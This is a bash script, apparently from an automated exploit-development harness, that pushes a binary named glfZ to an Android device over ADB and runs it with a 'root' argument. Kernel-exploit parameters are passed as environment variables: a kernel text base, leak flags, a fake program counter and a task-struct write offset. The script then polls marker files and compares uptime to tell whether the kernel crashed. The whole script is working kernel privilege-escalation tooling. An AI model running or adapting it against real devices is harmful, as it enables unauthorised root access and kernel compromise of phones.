#!/bin/bash
# 阶段2（链路验证，不碰 cred）：target = g_task+0x800（comm），期望设备存活 + comm 被清空
ADB="adb -s 192.168.31.142:5555"; BIN=${BIN:-/data/deepseek_harness_projects/dsh-go-repos/tmp/root/bin/glf.p17}
ENVS="G12_TEXT_BASE=0xffffff8008080000 G12_LEAK_VERIFY=1 G12_LEAK_X8=1 G12_W_TIMEOUT_MS=2000 G12_W_TIMEOUT_ABS=1 G12_RQ_DELAY_MS=50 G12_CLEAN1=1 G12_MC_TASKREL=0x800 G12_LEAK_X8=1 G12_TRIG_N=1 G12_PARK_SPIN=1 G12_TASK_FROM_CUR=1 G12_R1ONLY=1 G12_R1_PC=0xdead0000000000cc G12_R1_RIGHT=0 G12_PARK_FOREVER=1 G12_NO_EXIT=1 G12_FX2_UID=1 G12_SKIP_SLIDE=1 G12_MARK_SD=1"
wait_up(){ for i in $(seq 1 90); do timeout 8 $ADB connect 192.168.31.142:5555 >/dev/null 2>&1
  U=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r'); [ -n "$U" ] && { echo "$U"; return 0; }; sleep 12; done; return 1; }
U0=$(wait_up) || { echo "no device"; exit 0; }
timeout 30 $ADB shell 'rm -f /sdcard/gl_marks.txt /data/local/tmp/fx2_uid.txt' >/dev/null 2>&1
timeout 90 $ADB push $BIN /data/local/tmp/glfZ >/dev/null 2>&1
echo "md5=$(timeout 20 $ADB shell 'md5sum /data/local/tmp/glfZ'|cut -d' ' -f1|tr -d '\r')"
timeout 30 $ADB shell "cd /data/local/tmp && nohup sh -c '$ENVS ./glfZ root >/dev/null 2>&1' >/dev/null 2>&1 &" >/dev/null 2>&1
for k in $(seq 1 30); do
  sleep 6
  M=$(timeout 12 $ADB shell 'cat /sdcard/gl_marks.txt 2>/dev/null' 2>/dev/null|tr -d '\r'|tr '\n' '|')
  [ -n "$M" ] && echo "[t=$((k*6))s] ${M: -150}"
  case "$M" in *"park-forever"*|*"no-trigger"*) break;; esac
done
U1=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r')
V="CRASH"; [ -n "$U1" ] && [ "$U1" -gt "$U0" ] 2>/dev/null && V="ALIVE"
echo "[stage2] $V U0=$U0 U1=$U1"
